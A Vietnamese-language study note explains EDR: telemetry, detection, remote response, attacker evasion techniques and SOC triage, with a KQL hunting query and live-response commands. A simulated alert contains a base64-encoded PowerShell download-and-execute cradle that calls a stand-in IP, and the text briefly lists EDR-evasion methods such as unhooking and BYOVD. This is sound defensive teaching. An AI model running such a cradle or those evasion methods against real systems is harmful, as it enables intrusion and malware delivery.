# EDR (Endpoint Detection & Response)

## 1. Concept

Trong kỷ nguyên làm việc từ xa (**Remote Work**), các thiết bị đầu cuối (**Endpoints** như Laptop, Workstation, Server) thường xuyên hoạt động bên ngoài hàng rào mạng (Firewall) của công ty. **EDR (Endpoint Detection and Response)** là giải pháp bảo mật chuyên sâu giúp giám sát liên tục, phát hiện các mối đe dọa tinh vi (như Fileless Malware, tấn công Zero-day) và cho phép SOC phản ứng trực tiếp từ xa trên từng thiết bị đầu cuối — bất kể thiết bị đó đang ở đâu.

* **Các giải pháp EDR hàng đầu trên thị trường:** CrowdStrike Falcon, Microsoft Defender for Endpoint, SentinelOne EDR, Symantec EDR.
* **3 trụ cột của EDR:** **Visibility** (Tầm nhìn sâu) ➔ **Detection** (Phát hiện thông minh) ➔ **Response** (Phản ứng từ xa).&#x20;
* **Ví dụ thực tế (ELI5 — Tại sao có Antivirus rồi vẫn cần EDR?):**\
  Hãy coi một máy tính (Endpoint) là một **Sân bay**:
  * **Antivirus (AV) truyền thống** giống như **Nhân viên kiểm soát hộ chiếu (Xuất nhập cảnh)**: Họ chỉ đối chiếu mặt/hộ chiếu của hành khách với danh sách tội phạm đã biết (**Signature-based**). Nếu một tên trộm chuyên nghiệp dùng hộ chiếu sạch (chưa từng có tiền án — mã độc mới/Zero-day), AV sẽ cho qua dễ dàng.
  * **EDR** giống như **Đội an ninh tuần tra bên trong sân bay với hệ thống Camera CCTV và cảm biến chuyển động**: Ngay cả khi tên trộm lọt qua cửa xuất nhập cảnh, đội an ninh (EDR) vẫn giám sát chặt mọi **hành vi (Behavior)** của hắn — hắn có lảng vảng gần khu vực cấm không? Có bỏ lại túi đồ khả nghi không? Nếu phát hiện bất thường, đội an ninh lập tức khống chế và báo cáo toàn bộ băng ghi hình cho trung tâm chỉ huy.

## 2. Key Mechanism

#### Bước 1: Kiến trúc thu thập Telemetry (Agents ➔ EDR Console) <a href="#b-c-1-ki-n-tr-c-thu-th-p-telemetry-agents-edr-console" id="b-c-1-ki-n-tr-c-thu-th-p-telemetry-agents-edr-console"></a>

1. **EDR Agent (Sensor):** Một phần mềm nhẹ được cài trên từng Endpoint, đóng vai trò là "tai mắt" thu thập dữ liệu chi tiết gọi là **Telemetry** (hộp đen của thiết bị) theo thời gian thực:
   * Process Executions & Terminations (Chuỗi tiến trình cha-con — **Process Tree**).
   * Command-Line Activity (Các lệnh chạy trên CMD, PowerShell).
   * Network Connections (Kết nối ra ngoài C2, Lateral Movement).
   * File/Folder & Registry Modifications (Thay đổi file, tạo khóa tự khởi động Persistence).
2. **EDR Console:** Đóng vai trò là "bộ não" trung tâm, dùng Machine Learning, Threat Intelligence và logic tương quan để xâu chuỗi Telemetry thành các **Alerts** kèm đầy đủ ngữ cảnh. (Trong doanh nghiệp, EDR thường được tích hợp đổ Alert về **SIEM** để quản lý tập trung).

#### Bước 2: So sánh cách AV vs EDR xử lý một cuộc tấn công thực tế <a href="#b-c-2-so-s-nh-c-ch-av-vs-edr-x-l-m-t-cu-c-t-n-c-ng-th-c-t" id="b-c-2-so-s-nh-c-ch-av-vs-edr-x-l-m-t-cu-c-t-n-c-ng-th-c-t"></a>

Kịch bản: User mở file Word dính Macro độc hại ➔ Chạy PowerShell mã hóa ➔ Tiêm mã độc (Process Injection) vào svchost.exe ➔ Kết nối về máy chủ Hacker (C2).

| Giai đoạn tấn công                 | Phản ứng của Antivirus (AV)                 | Phản ứng của EDR                                                                   |
| ---------------------------------- | ------------------------------------------- | ---------------------------------------------------------------------------------- |
| **1. Tải file Word chứa Macro**    | Không làm gì nếu file chưa có Signature cũ. | Ghi nhận sự kiện tải file và bắt đầu theo dõi.                                     |
| **2. Mở file (winword.exe)**       | Bỏ qua vì winword.exe là phần mềm hợp lệ.   | Ghi nhận tiến trình winword.exe khởi chạy.                                         |
| **3. Macro gọi powershell.exe**    | Bỏ qua nếu chưa có mẫu nhận diện Macro.     | **Cảnh báo!** Phát hiện quan hệ Cha-Con bất thường (winword.exe ➔ powershell.exe). |
| **4. Chạy PowerShell Obfuscated**  | Thường bỏ sót các script bị mã hóa/làm rối. | **Cảnh báo!** Phát hiện chuỗi lệnh PowerShell bị làm rối (obfuscated).             |
| **5. Tiêm mã độc vào svchost.exe** | Mù hoàn toàn (không giám sát bộ nhớ RAM).   | **Cảnh báo!** Phát hiện hành vi **Process Injection** vào svchost.exe.             |
| **6. svchost.exe kết nối ra C2**   | Không có tầm nhìn ở mức mạng (Network).     | **Cảnh báo!** Phát hiện svchost.exe mở kết nối outbound bất thường.                |
| **Kết quả cuối cùng**              | Báo máy "Sạch" (Bỏ lọt tấn công).           | Tạo Alert kèm **toàn bộ chuỗi tấn công (Attack Chain)** để SOC xử lý ngay.         |

#### Bước 3: 5 Kỹ thuật Phát hiện (Detection) & 5 Hành động Phản ứng (Response) <a href="#b-c-3-5-k-thu-t-ph-t-hi-n-detection-5-h-nh-ng-ph-n-ng-response" id="b-c-3-5-k-thu-t-ph-t-hi-n-detection-5-h-nh-ng-ph-n-ng-response"></a>

* **Detection:** (1) Behavioral Detection (phát hiện hành vi bất thường như Word gọi PowerShell), (2) Anomaly Detection (so sánh với baseline bình thường), (3) IOC Matching (khớp Hash/IP từ Threat Intel), (4) MITRE ATT\&CK Mapping (tự động gắn nhãn Tactic/Technique như Persistence -> Scheduled Task), (5) Machine Learning (phát hiện tấn công không file/đa giai đoạn).
* **Response (Trực tiếp từ EDR Console):**
  1. **Isolate Host:** Cô lập hoàn toàn máy nhiễm khỏi mạng nội bộ để chặn lây lan (Lateral Movement), chỉ giữ lại kênh kết nối với EDR Console.
  2. **Terminate Process:** Diệt tiến trình độc hại (dùng cho server quan trọng không thể Isolate).
  3. **Quarantine:** Cách ly file độc hại vào vùng an toàn không thể thực thi.
  4. **Remote Access (VD: CrowdStrike RTR):** Mở shell điều khiển từ xa vào máy nạn nhân để chạy lệnh/script điều tra sâu.
  5. **Artefacts Collection:** Trích xuất từ xa các bằng chứng DFIR (Memory Dump, Event Logs, Registry Hives, Files).

## 3. Security Perspective <a href="#id-3-security-perspective-g-c-nh-n-b-o-m-t-quan-tr-ng-nh-t" id="id-3-security-perspective-g-c-nh-n-b-o-m-t-quan-tr-ng-nh-t"></a>

#### 🔴 Attacker View (Red Team) <a href="#attacker-view-red-team" id="attacker-view-red-team"></a>

Vì EDR giám sát quá sâu, các nhóm Red Team / Ransomware hiện đại phải dùng các kỹ thuật **Defense Evasion (MITRE TA0005)** để qua mặt EDR:

* **Living off the Land (LotL) & Obfuscation:** Tránh thả file .exe lên ổ đĩa (dễ bị khớp Hash), thay vào đó dùng PowerShell chạy trực tiếp trên RAM (**Fileless Malware**) kết hợp mã hóa Base64 (-EncodedCommand) để che giấu lệnh.
* **Process Injection / Process Hollowing:** Tiêm mã độc vào các tiến trình hệ thống uy tín của Windows (svchost.exe, explorer.exe) để ẩn mình khỏi tầm mắt người dùng và đánh lừa các rule đơn giản.
* **EDR Unhooking / BYOVD (Bring Your Own Vulnerable Driver):** Các kỹ thuật nâng cao dùng Direct Syscalls (như tool SysWhispers) để né các hàm hook của EDR Agent, hoặc lợi dụng driver Windows có lỗ hổng để tắt thẳng tiến trình EDR sensor.

#### 🔵 Defender View (Blue Team / SOC) <a href="#defender-view-blue-team-soc" id="defender-view-blue-team-soc"></a>

Chuyên gia SOC dựa vào **Process Tree** và **Command-line Telemetry** trên EDR để lật tẩy toàn bộ chuỗi tấn công, ngay cả khi mã độc không lưu file trên đĩa.

**Dấu hiệu nhận biết điển hình (Phishing Macro ➔ Fileless PowerShell ➔ Process Injection):**

* **Parent-Child Process bất thường:** WINWORD.EXE (hoặc EXCEL.EXE, OUTLOOK.EXE) sinh ra tiến trình con là powershell.exe, cmd.exe, mshta.exe hoặc wscript.exe (tương ứng Sysmon Event ID 1 / Windows 4688).
* **CommandLine chứa cờ làm rối:** Xuất hiện các tham số như -enc, -EncodedCommand, -w hidden, -nop, IEX (New-Object Net.WebClient).DownloadString(...).
* **Cross-Process Injection:** Tiến trình lạ tạo luồng từ xa (CreateRemoteThread — Sysmon Event ID 8) vào svchost.exe.

**Giả lập EDR Telemetry Alert (JSON) ánh xạ MITRE ATT\&CK:**

```hjson
{
  "edr_platform": "CrowdStrike Falcon / MS Defender",
  "alert_time": "2025-03-25T09:14:22Z",
  "hostname": "WKSTN-HR-04",
  "username": "l.tran",
  "severity": "Critical",
  "mitre_attack": {
    "tactics": ["Execution", "Defense Evasion", "Command and Control"],
    "techniques": ["T1059.001 (PowerShell)", "T1055 (Process Injection)"]
  },
  "process_tree": "explorer.exe -> WINWORD.EXE -> powershell.exe -> svchost.exe",
  "telemetry_details": {
    "parent_image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
    "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "command_line": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADIAMwAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA",
    "injected_target": "C:\\Windows\\System32\\svchost.exe (PID: 4120)",
    "network_outbound": "198.51.100.23:443 (ESTABLISHED)"
  }
}
```

Hành động của SOC: Giải mã chuỗi Base64 (phát hiện lệnh tải hxxp://198.51.100\[.]23/payload.ps1), xác nhận **True Positive**. Lập tức thực hiện **Isolate Host** đối với máy WKSTN-HR-04 trên EDR Console để chặn kết nối C2 và ngăn lây lan, sau đó thu thập **Memory Dump** của svchost.exe (PID 4120) phục vụ phân tích DFIR.

## 4. Useful Commands / Cheatsheet

#### 1. Truy vấn săn tìm hành vi Office gọi PowerShell (Microsoft Defender EDR - KQL) <a href="#id-1-truy-v-n-s-n-t-m-h-nh-vi-office-g-i-powershell-microsoft-defender-edr-kql" id="id-1-truy-v-n-s-n-t-m-h-nh-vi-office-g-i-powershell-microsoft-defender-edr-kql"></a>

```kql
// Tìm tất cả các máy trạm có tiến trình Office (Word/Excel) sinh ra PowerShell hoặc CMD
DeviceProcessEvents
| where InitiatingProcessFileName in~ ("winword.exe", "excel.exe", "powerpnt.exe")
| where FileName in~ ("powershell.exe", "cmd.exe", "wscript.exe", "mshta.exe")
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName, ProcessCommandLine
| sort by Timestamp desc
```

#### 2. Các lệnh thực chiến trên EDR Remote Shell (CrowdStrike RTR / Live Response) <a href="#id-2-c-c-l-nh-th-c-chi-n-tr-n-edr-remote-shell-crowdstrike-rtr-live-response" id="id-2-c-c-l-nh-th-c-chi-n-tr-n-edr-remote-shell-crowdstrike-rtr-live-response"></a>

```bash
# Liệt kê danh sách các tiến trình đang chạy trên máy nạn nhân để tìm PID độc hại
ps

# Kiểm tra các kết nối mạng đang mở (tìm kết nối bất thường tới C2 IP)
netstat

# Diệt (Terminate) tiến trình độc hại theo Process ID (VD: PID 4120)
kill 4120

# Tải file nghi vấn từ máy nạn nhân về Console để phân tích Malware/DFIR
get C:\Users\l.tran\Downloads\Invoice_2025.docm

# Giải mã nhanh chuỗi Base64 PowerShell (UTF-16LE) trên máy Linux của Analyst để đọc payload
echo "SQBFAFgAIAAo..." | base64 -d | iconv -f UTF-16LE -t UTF-8
```

